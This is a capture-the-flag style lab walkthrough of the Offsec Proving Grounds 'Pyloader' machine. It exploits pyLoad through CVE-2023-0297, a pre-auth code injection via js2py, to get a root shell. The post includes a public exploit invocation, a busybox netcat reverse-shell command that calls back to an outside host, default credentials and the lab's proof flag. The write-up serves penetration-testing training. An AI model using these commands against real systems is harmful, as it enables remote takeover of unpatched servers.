---
layout: post
title: "Offsec Proving Grounds - Pyloader Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-30
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, pyload, cve-2023-0297, pre-auth-rce, js2py]
img: ":2026-11-30-pyloader/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**PyLoader** — Linux · Intermediate Difficulty

Attack surface: pyload, cve-2023-0297, pre-auth-rce, js2py, root-service.

**local.txt:** `N/A (single-flag box)`
**proof.txt:** `b3977f40d950abcbc69494aa4b30c1d8`

IP: 192.168.218.26
Description: pyLoad download manager running as root. Pre-auth RCE via CVE-2023-0297 (js2py pyimport code injection) → direct root shell.

**Linux**
find loot

```
find / -name "local.txt" 2>/dev/null
```

```
hostname && whoami && cat /root/proof.txt && ip a
```

local.txt flag: N/A (single-flag box)
proof.txt flag: b3977f40d950abcbc69494aa4b30c1d8

## Vulnerabilities

- CVE-2023-0297 — pyLoad < 0.5.0b3.dev31 pre-auth RCE via `/flash/addcrypted2`
- pyLoad service running as root (direct root shell, no privesc required)
- Default credentials: pyload:pyload

## Findings

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.9p1 Ubuntu |
| 9666 | HTTP (pyLoad) | CherryPy/Cheroot 8.6.0 |

# Recon

```bash
export ip=192.168.218.26
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

**Open ports:** 22 (SSH), 9666 (pyLoad web UI)

Nmap identified `Cheroot/8.6.0` server header and redirect to `/login?next=http://192.168.218.26:9666/` — confirms pyLoad.

## Enumeration

Port 9666 redirects to `/login`. Default credentials `pyload:pyload` work (not needed for exploit).

pyLoad version confirmed vulnerable to CVE-2023-0297.

## Users & Credentials (any)

- pyload:pyload (web UI default)

## initial foothold

**CVE-2023-0297 — Pre-auth RCE via `/flash/addcrypted2`**

Root cause: `cnl_blueprint.py#L124` passes user-supplied `jk` parameter directly to `js2py.eval_js()`. The `pyimport` statement in js2py allows importing Python modules, so `pyimport os;os.system(...)` executes arbitrary OS commands. No authentication required.

```bash
# Confirm RCE (blind — no output returned)
python 51532.py -u http://192.168.218.26:9666 -c whoami

# Reverse shell
python 51532.py -u http://192.168.218.26:9666 -c "busybox nc 192.168.45.218 4444 -e /bin/bash"
```

EDB: 51532 | Reference: <https://github.com/bAuh0lz/CVE-2023-0297_Pre-auth_RCE_in_pyLoad>

Shell landed as `root` — pyLoad was running as the root user.

## privsec

Not required — initial shell was root.

## Proof

```
hostname && whoami && cat /root/proof.txt && ip a
```

```
pyloader
root
b3977f40d950abcbc69494aa4b30c1d8
inet 192.168.218.26/24
```
